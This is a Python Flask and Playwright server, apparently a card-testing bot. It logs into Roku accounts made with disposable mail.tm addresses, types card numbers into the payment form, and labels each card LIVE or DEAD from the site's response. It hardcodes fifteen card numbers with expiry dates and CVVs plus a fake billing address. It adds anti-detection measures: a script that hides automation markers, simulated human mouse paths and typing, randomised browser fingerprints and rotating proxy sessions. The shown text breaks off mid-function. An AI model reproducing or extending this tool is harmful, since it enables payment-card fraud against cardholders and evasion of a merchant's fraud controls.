# server.py — v8.0
#  · Rewrite basado en checker.py v5.5 (login que SÍ funciona)
#  · FIX CRÍTICO: slow_mo=150 (no 0) → React procesa cada evento
#  · FIX CRÍTICO: _human_type char-by-char (no fill()) → React actualiza estado
#  · FIX CRÍTICO: _warmup antes de login, _human_settle después
#  · FIX CRÍTICO: post-OTP NO navega, espera redirect natural de Roku
#  · FIX CRÍTICO: submit simple (role button + Enter), no 5 estrategias
#  · Worker dedicado Playwright (modal persiste entre requests)
#  · Proxy OPCIONAL (default OFF — puede ser bloqueado por Roku)
#  · Screenshot SIEMPRE + endpoints /api/debug/screenshots para verlos
#  · Versión estable para recuperar funcionalidad base
import os
import re
import time
import base64
import logging
import random
import threading
import queue
import uuid
import secrets
import subprocess
from datetime import datetime
from flask import Flask, request, jsonify, send_file
from flask_cors import CORS
from playwright.sync_api import sync_playwright, TimeoutError as PlaywrightTimeout

import account_store
from mailtm_email import MailTMEmail

# ========== CONFIGURACIÓN ==========
HEADLESS = os.environ.get('HEADLESS', 'false').lower() == 'true'
SLOW_MO = int(os.environ.get('SLOW_MO', '150'))  # 🔑 clave para React/MUI
ROKU_HOME_URL = 'https://my.roku.com/'
ROKU_ACCOUNT_URL = 'https://my.roku.com/account'
ROKU_PAYMENT_URL = 'https://my.roku.com/payment/account'

SYNC_TOKEN = os.environ.get('SYNC_TOKEN', '')
DEBUG_BROWSE_TOKEN = os.environ.get('DEBUG_BROWSE_TOKEN', '') or SYNC_TOKEN

OTP_WAIT = int(os.environ.get('OTP_WAIT', '120'))
MAX_RETRIES_PER_CARD = int(os.environ.get('MAX_RETRIES_PER_CARD', '2'))
MAX_ACCOUNT_RETRIES = int(os.environ.get('MAX_ACCOUNT_RETRIES', '3'))
POST_OTP_REDIRECT_WAIT = int(os.environ.get('POST_OTP_REDIRECT_WAIT', '30'))
POST_LOGIN_SETTLE = int(os.environ.get('POST_LOGIN_SETTLE', '3'))

MAX_CONSECUTIVE_TEMP_ERRORS = int(os.environ.get('MAX_CONSECUTIVE_TEMP_ERRORS', '3'))

DEBUG_SCREENSHOTS_DIR = os.environ.get('DEBUG_SCREENSHOTS_DIR', './debug_screenshots')
ENABLE_DEBUG_SCREENSHOTS = os.environ.get('ENABLE_DEBUG_SCREENSHOTS', 'true').lower() == 'true'

# ═══════════════════════════════════════════════════════════════════
# 🔌 PROXY (OPCIONAL — default OFF. Puede causar bloqueos de Roku)
# ═══════════════════════════════════════════════════════════════════
PROXY_ENABLED = os.environ.get('PROXY_ENABLED', 'false').lower() == 'true'
PROXY_HOST = os.environ.get('PROXY_HOST', '')
PROXY_PORT = os.environ.get('PROXY_PORT', '')
PROXY_USER = os.environ.get('PROXY_USER', '')
PROXY_PASS = os.environ.get('PROXY_PASS', '')
PROXY_ROTATE_SESSION = os.environ.get('PROXY_ROTATE_SESSION', 'true').lower() == 'true'
PROXY_SESSION_LIFE_MIN = int(os.environ.get('PROXY_SESSION_LIFE_MIN', '30'))


def _build_proxy_config():
    if not PROXY_ENABLED or not PROXY_HOST or not PROXY_PORT:
        return None
    username = PROXY_USER
    if PROXY_ROTATE_SESSION and username:
        if '_session-' not in username:
            session_id = secrets.token_hex(6)
            username = f"{username}_session-{session_id}"
            if PROXY_SESSION_LIFE_MIN > 0 and '_life-' not in username:
                username = f"{username}_life-{PROXY_SESSION_LIFE_MIN}"
    return {
        'server': f'http://{PROXY_HOST}:{PROXY_PORT}',
        'username': username,
        'password': PROXY_PASS,
    }


BILLING_ADDRESS = "Av. Reforma 123"
BILLING_CITY = "Ciudad de México"
BILLING_REGION = "CDMX"
BILLING_POSTAL = "06000"
FIXED_CVV = "0000"

CARD_INPUTS = [
    "5256784430016294|03|2030|538",
    "5256784430057793|03|2030|712",
    "5256784430073196|03|2030|465",
    "5256784430030097|03|2030|245",
    "5256784430038298|03|2030|445",
    "5256784430072495|03|2030|539",
    "5256784430021690|03|2030|237",
    "5256784430017490|03|2030|678",
    "5256784430038991|03|2030|952",
    "5256784430012590|03|2030|261",
    "5256784430089390|03|2030|425",
    "5256784430096494|03|2030|953",
    "5256784430097591|03|2030|348",
    "5256784430019595|03|2030|237",
    "5256784430003995|03|2030|258",
]

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

app = Flask(__name__)
CORS(app)

_check_lock = threading.Lock()


def _url_is_auth(url):
    u = (url or "").lower()
    return any(x in u for x in ('/signin', '/login', '/auth', 'sessiontimeout'))


def _force_all_ready_on_boot():
    try:
        all_accs = account_store.list_accounts()
        forced = 0
        for acc in all_accs:
            email = acc.get('email')
            if email and acc.get('status') != 'ready':
                if account_store.force_ready(email):
                    forced += 1
        return forced
    except Exception as e:
        logger.error(f"❌ _force_all_ready_on_boot: {e}")
        return 0


# ═══════════════════════════════════════════════════════════════════
# WORKER DEDICADO
# ═══════════════════════════════════════════════════════════════════
_worker_queue = queue.Queue()
_worker_results = {}
_worker_results_lock = threading.Lock()
_worker_thread = None
_worker_started_lock = threading.Lock()

_worker_state = {
    'checker': None, 'playwright': None, 'browser': None,
    'context': None, 'page': None,
    'account_email': None, 'account_password': None,
    'email_id': None, 'mailtm_password': None,
    'created_at': None, 'last_used_at': None,
}


def _ensure_worker():
    global _worker_thread
    with _worker_started_lock:
        if _worker_thread is not None and _worker_thread.is_alive():
            return
        _worker_thread = threading.Thread(target=_worker_loop, daemon=True, name="playwright-worker")
        _worker_thread.start()
        logger.info("🧵 Worker Playwright iniciado")


def _worker_loop():
    while True:
        try:
            job = _worker_queue.get()
        except Exception:
            continue
        if job is None:
            break
        job_id, func, args, kwargs = job
        try:
            result = func(*args, **kwargs)
            with _worker_results_lock:
                _worker_results[job_id] = ('ok', result)
        except Exception as e:
            logger.error(f"❌ Worker job error: {e}")
            with _worker_results_lock:
                _worker_results[job_id] = ('error', e)


def _submit_to_worker(func, *args, timeout=900, **kwargs):
    _ensure_worker()
    job_id = str(uuid.uuid4())
    _worker_queue.put((job_id, func, args, kwargs))
    start = time.time()
    while time.time() - start < timeout:
        with _worker_results_lock:
            res = _worker_results.get(job_id)
        if res is not None:
            with _worker_results_lock:
                _worker_results.pop(job_id, None)
            status, result = res
            if status == 'error':
                raise result
            return result
        time.sleep(0.05)
    with _worker_results_lock:
        _worker_results.pop(job_id, None)
    raise TimeoutError(f"Worker timeout after {timeout}s")


def _kill_orphan_chromium(reason=""):
    try:
        r = subprocess.run(
            ['pkill', '-9', '-f', 'chrom.*--disable-blink-features=AutomationControlled'],
            timeout=5, capture_output=True
        )
        if r.returncode == 0:
            logger.warning(f"🔪 Chromium huérfano killed ({reason or 'manual'})")
        return True
    except Exception as e:
        logger.debug(f"pkill failed: {e}")
        return False


# ── operaciones DENTRO del worker ────────────────────────────
def _w_create_session():
    tried = []
    for attempt in range(1, MAX_ACCOUNT_RETRIES + 1):
        account = account_store.get_next_ready(exclude_emails=tried)
        if not account:
            logger.error(f"❌ get_next_ready None. Stats: {account_store.stats()}")
            return None, None
        email = account['email']
        email_id = account.get('email_id')
        mailtm_password = account.get('mailtm_password')
        tried.append(email)
        logger.info(f"═══ [crear sesión] {attempt}/{MAX_ACCOUNT_RETRIES} cuenta={email} ═══")
        checker = RokuPaymentChecker(headless=HEADLESS)
        playwright = browser = context = page = None
        try:
            playwright = sync_playwright().start()
            browser = checker._launch_browser(playwright)
            ua = checker._random_user_agent()
            vp = checker._random_viewport()
            proxy_config = _build_proxy_config()
            context_kwargs = dict(
                user_agent=ua, viewport=vp, locale='es-MX',
                timezone_id='America/Mexico_City',
                extra_http_headers={
                    'Accept-Language': 'es-MX,es;q=0.9,en-US;q=0.8,en;q=0.7',
                    'DNT': '1',
                },
                ignore_https_errors=True,
            )
            if proxy_config:
                context_kwargs['proxy'] = proxy_config
                logger.warning(
                    f"🔌 Proxy ACTIVO → {proxy_config['server']} "
                    f"(puede causar bloqueos en Roku)"
                )
            else:
                logger.info("🔌 Proxy DESHABILITADO (conexión directa)")
            context = browser.new_context(**context_kwargs)
            try:
                context.clear_cookies()
                context.clear_permissions()
            except Exception:
                pass
            context.add_init_script(checker._stealth_js())
            page = context.new_page()
            login_ok = checker.login_existing_account(
                page, email, account['password'], email_id, mailtm_password,
            )
            if not login_ok:
                logger.warning("   ⚠️ Login falló → ready y probar siguiente")
                account_store.mark_ready(email, "login_failed_retry_available")
                checker._cleanup(page, context, browser, playwright)
                continue
            # 🔑 Settle post-login (v5.5 pattern)
            logger.info(f"⏳ Settle {POST_LOGIN_SETTLE}s después de login OK...")
            time.sleep(POST_LOGIN_SETTLE)
            try:
                checker._human_settle(page, seconds=2)
            except Exception:
                pass
            _worker_state.update({
                'checker': checker, 'playwright': playwright, 'browser': browser,
                'context': context, 'page': page, 'account_email': email,
                'account_password': account['password'], 'email_id': email_id,
                'mailtm_password': mailtm_password,
                'created_at': datetime.now(), 'last_used_at': datetime.now(),
            })
            logger.info(f"✅ Sesión creada: {email}")
            return email, page
        except Exception as e:
            logger.error(f"❌ Excepción creando sesión: {e}")
            try:
                checker._cleanup(page, context, browser, playwright)
            except Exception:
                pass
            try:
                account_store.mark_ready(email, f"create_session_error: {str(e)[:60]}")
            except Exception:
                pass
            continue
    return None, None


def _w_close_session(reason="session_closed"):
    if _worker_state['page']:
        email = _worker_state['account_email']
        logger.info(f"🔒 Cerrando sesión de {email} (reason={reason})")
        try:
            if email:
                account_store.mark_ready(email, reason)
                logger.info(f"🔓 {email} → ready")
        except Exception as e:
            logger.warning(f"⚠️ No se pudo marcar ready: {e}")

    def _close_with_timeout(obj, closer, name, tmo_s):
        if not obj:
            return True
        done = threading.Event()

        def _run():
            try:
                closer(obj)
            except Exception:
                pass
            finally:
                done.set()

        t = threading.Thread(target=_run, daemon=True)
        t.start()
        if not done.wait(timeout=tmo_s):
            logger.warning(f"⚠️ {name}.close() timeout tras {tmo_s}s → colgado")
            return False
        return True

    _close_with_timeout(_worker_state.get('page'), lambda o: o.close(), 'page', 8)
    _close_with_timeout(_worker_state.get('context'), lambda o: o.close(), 'context', 8)
    ok_browser = _close_with_timeout(_worker_state.get('browser'), lambda o: o.close(), 'browser', 12)
    _close_with_timeout(_worker_state.get('playwright'), lambda o: o.stop(), 'playwright', 8)

    if not ok_browser:
        _kill_orphan_chromium(reason=reason)

    _worker_state.update({
        'checker': None, 'playwright': None, 'browser': None,
        'context': None, 'page': None, 'account_email': None,
        'account_password': None, 'email_id': None, 'mailtm_password': None,
        'created_at': None, 'last_used_at': None,
    })


def _w_is_alive():
    if not _worker_state['page']:
        return False
    try:
        url = _worker_state['page'].url or ""
        if _url_is_auth(url):
            logger.warning(f"⚠️ Sesión expirada (URL={url[:90]})")
            _w_close_session("session_expired_signin")
            return False
        _ = _worker_state['page'].url
        return True
    except Exception as e:
        logger.warning(f"⚠️ Sesión muerta: {e}")
        _w_close_session("browser_died")
        return False


def _w_session_status():
    alive = _w_is_alive()
    return {
        'active': alive,
        'account': _worker_state['account_email'] if alive else None,
        'created_at': _worker_state['created_at'].isoformat() if _worker_state['created_at'] else None,
        'last_used_at': _worker_state['last_used_at'].isoformat() if _worker_state['last_used_at'] else None,
    }


def _w_process_payment(cards):
    if not _w_is_alive():
        if _worker_state['page'] or _worker_state['account_email']:
            _w_close_session(reason="browser_died_preflight")
        logger.info("🆕 Creando nueva sesión")
        email, page = _w_create_session()
        if not page:
            return {
                'ok': False, 'no_accounts': True,
                'stats': account_store.stats(),
                'card_results': [], 'email': None, 'close_reason': None,
                'screenshot': None, 'screenshot_reason': None, 'screenshot_card': None,
            }

    checker = _worker_state['checker']
    page = _worker_state['page']
    email = _worker_state['account_email']
    account_info = {
        'email': email,
        'password': _worker_state.get('account_password'),
        'email_id': _worker_state.get('email_id'),
        'mailtm_password': _worker_state.get('mailtm_password'),
    }
    logger.info(f"🌐 [check-card] {len(cards)} tarjeta(s)")

    try:
        card_results, close_reason = checker._process_payment(page, cards, account_info=account_info)
    except Exception as e:
        logger.error(f"❌ Error en payment: {e}")
        try:
            checker._ensure_screenshot(page, f"exception_{str(e)[:30]}")
        except Exception:
            pass
        _w_close_session(f"process_payment_exception: {str(e)[:60]}")
        return {
            'ok': False, 'no_accounts': False,
            'reason': f'exception: {str(e)[:100]}',
            'card_results': [], 'email': email, 'close_reason': None,
            'screenshot': checker._last_result_screenshot,
            'screenshot_reason': checker._last_result_reason,
            'screenshot_card': checker._last_result_card,
        }

    try:
        checker._ensure_screenshot(page, close_reason or "batch_end")
    except Exception:
        pass

    if close_reason:
        _w_close_session(close_reason)
    else:
        ended_in_auth = False
        try:
            ended_in_auth = checker._page_is_auth(page)
        except Exception:
            ended_in_auth = True
        if ended_in_auth:
            logger.warning("🚪 check-card terminó en signin → cerrando sesión")
            _w_close_session("ended_in_signin")
            close_reason = "ended_in_signin"

    return {
        'ok': True, 'no_accounts': False,
        'card_results': card_results, 'email': email, 'close_reason': close_reason,
        'screenshot': checker._last_result_screenshot,
        'screenshot_reason': checker._last_result_reason,
        'screenshot_card': checker._last_result_card,
    }


def _w_warm_session():
    if _w_is_alive():
        return {
            'success': True, 'status': 'ALREADY_ACTIVE',
            'session_account': _worker_state['account_email'],
        }
    email, page = _w_create_session()
    if not page:
        return {'success': False, 'status': 'NO_ACCOUNTS', 'stats': account_store.stats()}
    return {'success': True, 'status': 'SESSION_READY', 'email': email, 'url': page.url}


def _w_end_session():
    _w_close_session("manual_end_session")
    return {'success': True}


# =====================================================================
# CHECKER — v8.0 (basado en v5.5 que funciona)
# =====================================================================
class RokuPaymentChecker:
    PAYMENT_PAUSE = 2.5
    FAST_PAUSE = 0.5

    def __init__(self, headless=True):
        self.headless = headless
        self._last_result_screenshot = None
        self._last_result_reason = None
        self._last_result_card = None
        self._consecutive_temp_errors = 0
        if ENABLE_DEBUG_SCREENSHOTS:
            try:
                os.makedirs(DEBUG_SCREENSHOTS_DIR, exist_ok=True)
            except Exception:
                pass

    # ── DEBUG / CAPTURE ──────────────────────────────────────
    def _debug_shot(self, page, event, extra=""):
        try:
            url = ""
            try:
                url = page.url or ""
            except Exception:
                pass
            logger.info(f"📸 [{event}] url={url[:100]} {extra}")
            if not ENABLE_DEBUG_SCREENSHOTS:
                return
            ts = datetime.now().strftime('%Y%m%d_%H%M%S_%f')[:-3]
            safe = re.sub(r'[^a-zA-Z0-9_-]+', '_', event)[:50]
            path = os.path.join(DEBUG_SCREENSHOTS_DIR, f"{ts}_{safe}.png")
            ss = page.screenshot(full_page=True, timeout=5000)
            with open(path, 'wb') as f:
                f.write(ss)
            logger.info(f"📸 guardado: {path}")
        except Exception as e:
            logger.debug(f"debug_shot failed: {e}")

    def _capture_result_state(self, page, card_last4, reason):
        for attempt in range(3):
            try:
                ss = page.screenshot(full_page=True, timeout=5000)
                self._last_result_screenshot = base64.b64encode(ss).decode()
                self._last_result_reason = reason
                self._last_result_card = card_last4
                if ENABLE_DEBUG_SCREENSHOTS:
                    try:
                        ts = datetime.now().strftime('%Y%m%d_%H%M%S_%f')[:-3]
                        path = os.path.join(DEBUG_SCREENSHOTS_DIR, f"{ts}_result_{reason}_{card_last4}.png")
                        with open(path, 'wb') as f:
                            f.write(ss)
                        logger.info(f"📸 resultado guardado: {path}")
                    except Exception:
                        pass
                return
            except Exception as e:
                if attempt < 2 and 'closed' in str(e).lower():
                    logger.warning(f"⚠️ screenshot intento {attempt+1}: {e}")
                    time.sleep(0.4)
                else:
                    logger.warning(f"⚠️ No se pudo capturar screenshot: {e}")
                    return

    def _ensure_screenshot(self, page, reason="no_result"):
        if self._last_result_screenshot:
            return
        try:
            self._capture_result_state(page, "0000", reason)
        except Exception:
            pass

    def _stealth_js(self):
        return """
            Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
            Object.defineProperty(navigator, 'languages', { get: () => ['es-MX', 'es', 'en-US', 'en'] });
            Object.defineProperty(navigator, 'plugins', {
                get: () => [{ name: 'PDF Viewer', filename: 'internal-pdf-viewer', description: 'Portable Document Format' }]
            });
            if (!window.chrome) { window.chrome = { runtime: {}, loadTimes: function() {}, csi: function() {}, app: {} }; }
            Object.defineProperty(navigator, 'hardwareConcurrency', { get: () => 8 });
            Object.defineProperty(navigator, 'platform', { get: () => 'Win32' });
            Object.defineProperty(navigator, 'vendor', { get: () => 'Google Inc.' });
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Array;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Promise;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Symbol;
        """

    def _random_user_agent(self):
        return random.choice([
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        ])

    def _random_viewport(self):
        return random.choice([
            {'width': 1366, 'height': 768},
            {'width': 1920, 'height': 1080},
            {'width': 1536, 'height': 864},
        ])

    def _launch_browser(self, playwright):
        logger.info(f"🌐 Lanzando Chromium (headless={self.headless}, slow_mo={SLOW_MO})...")
        browser = playwright.chromium.launch(
            headless=self.headless,
            slow_mo=SLOW_MO,  # 🔑 KEY FIX: React necesita delays entre eventos
            args=[
                '--no-sandbox', '--disable-setuid-sandbox',
                '--disable-blink-features=AutomationControlled',
                '--disable-dev-shm-usage',
                '--no-first-run', '--no-default-browser-check',
                '--window-size=1366,768',
            ]
        )
        logger.info("🌐 Chromium lanzado ✅")
        return browser

    def _cleanup(self, page, context, browser, playwright):
        for obj, name in ((page, "page"), (context, "context"),
                          (browser, "browser"), (playwright, "playwright")):
            try:
                if obj:
                    obj.close() if name != "playwright" else obj.stop()
            except Exception:
                pass

    # ── HUMAN BEHAVIOR ───────────────────────────────────────
    def _human_delay(self, min_s=0.3, max_s=0.8):
        time.sleep(random.uniform(min_s, max_s))

    def _bezier_move(self, page, start, end, steps=25):
        try:
            sx, sy = start
            ex, ey = end
            cx = sx + (ex - sx) * 0.5 + random.randint(-100, 100)
            cy = sy + (ey - sy) * 0.5 + random.randint(-100, 100)
            for i in range(1, steps + 1):
                t = i / steps
                x = (1 - t) ** 2 * sx + 2 * (1 - t) * t * cx + t ** 2 * ex
                y = (1 - t) ** 2 * sy + 2 * (1 - t) * t * cy + t ** 2 * ey
                page.mouse.move(x, y)
                time.sleep(random.uniform(0.005, 0.02))
        except Exception:
            pass

    def _human_move_to(self, page, x, y):
        try:
            vp = page.viewport_size or {'width': 1366, 'height': 768}
            self._bezier_move(
                page,
                (random.randint(100, vp['width'] - 100), random.randint(100, vp['height'] - 100)),
                (x, y),
            )
        except Exception:
            try:
                page.mouse.move(x, y)
            except Exception:
                pass

    def _warmup(self, page, seconds=5):
        logger.info(f"🔥 Warm-up: {seconds}s...")
        start = time.time()
        vp = page.viewport_size or {'width': 1366, 'height': 768}
        while time.time() - start < seconds:
            try:
                self._human_move_to(
                    page,
                    random.randint(150, vp['width'] - 150),
                    random.randint(150, vp['height'] - 150),
                )
                self._human_delay(0.4, 1.0)
                if random.random() < 0.4:
                    page.mouse.wheel(0, random.randint(80, 400))
                    self._human_delay(0.3, 0.8)
            except Exception:
                break

    def _human_settle(self, page, seconds=2):
        try:
            start = time.time()
            vp = page.viewport_size or {'width': 1366, 'height': 768}
            while time.time() - start < seconds:
                self._human_move_to(
                    page,
                    random.randint(150, vp['width'] - 150),
                    random.randint(150, vp['height'] - 150),
                )
                self._human_delay(0.3, 0.7)
        except Exception:
            pass

    def _jiggle(self, page):
        try:
            vp = page.viewport_size or {'width': 1366, 'height': 768}
            self._human_move_to(
                page,
                random.randint(100, vp['width'] - 100),
                random.randint(100, vp['height'] - 100),
            )
            self._human_delay(0.3, 0.8)
        except Exception:
            pass

    def _human_type(self, page, locator, value, field_name):
        """
        🔑 KEY FIX: type char-by-char con delays.
        React/MUI requiere keydown events reales para actualizar su state.
        fill() NO funciona con Roku.
        """
        try:
            locator.scroll_into_view_if_needed(timeout=3000)
            box = locator.bounding_box()
            if box:
                self._human_move_to(
                    page,
                    box['x'] + box['width'] * 0.5,
                    box['y'] + box['height'] * 0.5,
                )
                self._human_delay(0.2, 0.5)
            locator.click()
            self._human_delay(0.3, 0.7)
            try:
                locator.fill("")
            except Exception:
                pass
            self._human_delay(0.2, 0.4)
            for char in value:
                locator.type(char, delay=0)
                if random.random() < 0.15:
                    time.sleep(random.uniform(0.15, 0.4))
                else:
                    time.sleep(random.uniform(0.05, 0.15))
            self._human_delay(0.3, 0.6)
            if locator.input_value() == value:
                logger.info(f"   ✅ {field_name} = '{value}'")
                return True
            return False
        except Exception as e:
            logger.debug(f"human_type {field_name}: {e}")
            return False

    def _try_fill(self, page, candidates, value, field_name):
        for sel in candidates:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0:
                    continue
                if not loc.is_visible() or not loc.is_editable():
                    continue
                if self._human_type(page, loc, value, field_name):
                    return True
            except Exception:
                pass
        logger.error(f"   ❌ NO se pudo rellenar {field_name}")
        return False

    def _fill_mui_input(self, page, selector_candidates, value, field_name):
        value_digits = re.sub(r'\D', '', value)
        is_numeric = len(value_digits) >= 6
        for sel in selector_candidates:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                box = loc.bounding_box()
                if box:
                    self._human_move_to(
                        page,
                        box['x'] + box['width'] * 0.5,
                        box['y'] + box['height'] * 0.5,
                    )
                    self._human_delay(0.2, 0.5)
                loc.click()
                self._human_delay(0.2, 0.4)
                loc.fill("", timeout=3000)
                self._human_delay(0.1, 0.3)
                for char in value:
                    loc.type(char, delay=0)
                    time.sleep(random.uniform(0.04, 0.12))
                self._human_delay(0.4, 0.8)
                current = loc.input_value()
                current_digits = re.sub(r'\D', '', current)
                match = (current_digits == value_digits) if is_numeric else (current == value)
                if match:
                    logger.info(f"      ✅ {field_name} = '{current}'")
                    return True
            except Exception:
                pass
        return False

    def _replace_card_number(self, page, card_number):
        expected_digits = re.sub(r'\D', '', card_number)
        for sel in ['input#roku-pay-card-form-number',
                    'input[data-cy="roku-pay-card-form-number-input"]',
                    'input[name="cc_number"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                box = loc.bounding_box()
                if box:
                    self._human_move_to(page, box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
                    self._human_delay(0.2, 0.4)
                loc.dblclick()
                self._human_delay(0.3, 0.6)
                page.keyboard.press("Backspace")
                self._human_delay(0.2, 0.4)
                if loc.input_value():
                    loc.fill("")
                    self._human_delay(0.1, 0.3)
                for char in card_number:
                    loc.type(char, delay=0)
                    time.sleep(random.uniform(0.05, 0.15))
                self._human_delay(0.4, 0.8)
                if re.sub(r'\D', '', loc.input_value()) == expected_digits:
                    logger.info(f"      ✅ Número reemplazado = '{loc.input_value()}'")
                    return True
            except Exception:
                pass
        return False

    def _fill_card_number_smart(self, page, card_number):
        for sel in ['input#roku-pay-card-form-number',
                    'input[data-cy="roku-pay-card-form-number-input"]',
                    'input[name="cc_number"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                current = loc.input_value() or ""
                if len(re.sub(r'\D', '', current)) >= 13:
                    return self._replace_card_number(page, card_number)
                return self._fill_mui_input(page, [sel], card_number, "Número tarjeta")
            except Exception:
                continue
        return False

    def _ensure_address_filled(self, page):
        fields = [
            (['input#roku-pay-billing-address-line1'], BILLING_ADDRESS, "Dirección"),
            (['input#roku-pay-billing-address-city'], BILLING_CITY, "Ciudad"),
            (['input#roku-pay-billing-address-state'], BILLING_REGION, "Región"),
            (['input#roku-pay-billing-address-postalCode'], BILLING_POSTAL, "Código Postal"),
        ]
        for selectors, value, name in fields:
            filled = False
            for sel in selectors:
                try:
                    loc = page.locator(sel).first
                    if loc.count() > 0 and loc.is_visible() and loc.input_value().strip():
                        filled = True
                        break
                except Exception:
                    pass
            if not filled:
                self._fill_mui_input(page, selectors, value, name)
                self._human_delay(0.3, 0.7)

    def _close_modal_x(self, page):
        try:
            btn = page.locator('button:has(svg path[d*="M4.565 4.146"])').first
            if btn.count() > 0 and btn.is_visible():
                self._human_move_to(page, 0, 0)
                btn.click()
                self._human_delay(1.5, 2.5)
                return True
        except Exception:
            pass
        try:
            page.keyboard.press("Escape")
            self._human_delay(1.0, 2.0)
            return True
        except Exception:
            pass
        return False

    def _modal_is_open(self, page):
        for sel in [
            'input#roku-pay-card-form-number',
            'input[data-cy="roku-pay-card-form-number-input"]',
            'input[name="cc_number"]',
            'input[autocomplete="cc-number"]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible(timeout=200):
                    return True
            except Exception:
                pass
        return False

    def _open_card_panel_normal(self, page):
        try:
            option = page.locator('p:has-text("Tarjeta de crédito o débito")').first
            if option.count() > 0 and option.is_visible():
                box = option.bounding_box()
                if box:
                    self._human_move_to(page, box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
                    self._human_delay(0.3, 0.7)
                option.click()
                logger.info("   ✅ Panel abierto")
                self._human_delay(1.5, 2.5)
                return True
        except Exception:
            pass
        try:
            self._human_delay(0.5, 1.0)
            page.locator('text=Tarjeta de crédito').first.click(timeout=3000)
            logger.info("   ✅ Panel abierto (fallback)")
            self._human_delay(1.5, 2.5)
            return True
        except Exception:
            pass
        return False

    def _click_replace_payment_method(self, page):
        self._human_delay(1.0, 2.0)
        replace_clicked = False
        try:
            link = page.locator('[data-cy="roku-pay-mop-card-replace-link"]').first
            if link.count() > 0 and link.is_visible():
                box = link.bounding_box()
                if box:
                    self._human_move_to(page, box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
                    self._human_delay(0.3, 0.6)
                link.click()
                replace_clicked = True
        except Exception:
            pass
        if not replace_clicked:
            try:
                link = page.get_by_text('Reemplazar el método de pago').first
                if link.count() > 0 and link.is_visible():
                    link.click()
                    replace_clicked = True
            except Exception:
                pass
        if not replace_clicked:
            return self._open_card_panel_normal(page)
        self._human_delay(1.5, 2.5)
        return self._open_card_panel_normal(page)

    def _page_is_auth(self, page):
        try:
            url = (page.url or "").lower()
            if _url_is_auth(url):
                return True
            for sel in [
                'input[type="password"]', 'input#password',
                'button:has-text("Iniciar sesión")', 'button:has-text("Sign In")',
            ]:
                try:
                    if page.locator(sel).first.is_visible(timeout=200):
                        return True
                except Exception:
                    pass
            return False
        except Exception:
            return False

    def _page_is_logged_in(self, page):
        try:
            url = (page.url or "").lower()
            if _url_is_auth(url):
                return False
            for sel in [
                'button:has-text("Actualizar métodos de pago")',
                '[data-cy="payment-title"]',
                'p:has-text("Tarjeta de crédito o débito")',
                'text=Reemplazar el método de pago',
                'input#roku-pay-card-form-number',
            ]:
                try:
                    if page.locator(sel).first.is_visible(timeout=300):
                        return True
                except Exception:
                    pass
            return False
        except Exception:
            return False

    def _wait_for_login_state(self, page, timeout_s=6):
        start = time.time()
        while time.time() - start < timeout_s:
            try:
                url = (page.url or "").lower()
                if _url_is_auth(url):
                    return 'auth'
                if self._page_is_logged_in(page):
                    return 'logged_in'
                if 'payment/account' in url:
                    time.sleep(0.3)
                    continue
            except Exception:
                pass
            time.sleep(0.2)
        return 'unknown'

    # ── DETECCIÓN DE RESULTADO ──────────────────────────────
    def _visible_text(self, page, pattern):
        try:
            loc = page.get_by_text(re.compile(pattern, re.IGNORECASE))
            cnt = loc.count()
            if cnt == 0:
                return False
            for i in range(min(cnt, 3)):
                try:
                    if loc.nth(i).is_visible(timeout=30):
                        return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _has_success_signal(self, page, card_last4):
        for pat in [r'se guard[óo] tu m[ée]todo de pago',
                    r'm[ée]todo de pago guardado',
                    r'payment method (?:was )?saved']:
            if self._visible_text(page, pat):
                return True
        try:
            loc = page.locator(f"text=/[•●○▪▫◾◽*]{{2,}}\\s*{re.escape(card_last4)}/")
            for i in range(min(loc.count(), 3)):
                try:
                    if loc.nth(i).is_visible(timeout=30):
                        return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _has_decline_signal(self, page):
        for pat in [
            r'no se puede validar tu informaci[oó]n de pago',
            r'comprueba los datos de tu tarjeta y vuelve a intentarlo',
            r'no se puede validar.{0,150}comprueba los datos',
        ]:
            if self._visible_text(page, pat):
                return True
        return False

    def _has_temp_error_signal(self, page):
        if self._has_decline_signal(page):
            return False
        for pat in [
            r'se produjo un error\.?\s*vuelve a intentarlo',
            r'se produjo un error',
            r'algo sali[oó] mal',
        ]:
            if self._visible_text(page, pat):
                return True
        try:
            alerts = page.locator('[role="alert"]')
            for i in range(min(alerts.count(), 3)):
                try:
                    if alerts.nth(i).is_visible(timeout=30):
                        txt = (alerts.nth(i).inner_text(timeout=100) or "").lower()
                        if 'se produjo un error' in txt or 'vuelve a intentarlo' in txt:
                            if 'no se puede validar' in txt:
                                return False
                            return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _has_error_signal_any(self, page):
        return self._has_decline_signal(page) or self._has_temp_error_signal(page)

    def _detect_payment_result(self, page, card_last4, timeout=20):
        logger.info(f"   ⏳ Esperando resultado para ****{card_last4}...")
        self._human_delay(2.0, 3.5)

        # v5.5: esperar que error previo se limpie antes de chequear nuevo
        for _ in range(6):
            if not self._has_error_signal_any(page):
                break
            time.sleep(1)

        start = time.time()
        while time.time() - start < timeout:
            if self._has_success_signal(page, card_last4):
                logger.info("   ✅ Éxito → LIVE")
                self._capture_result_state(page, card_last4, 'live')
                return 'LIVE', 'success_visible'
            if self._has_decline_signal(page):
                logger.warning("   ❌ Decline → DEAD")
                self._capture_result_state(page, card_last4, 'dead')
                return 'DEAD', 'decline_long_message'
            if self._has_temp_error_signal(page):
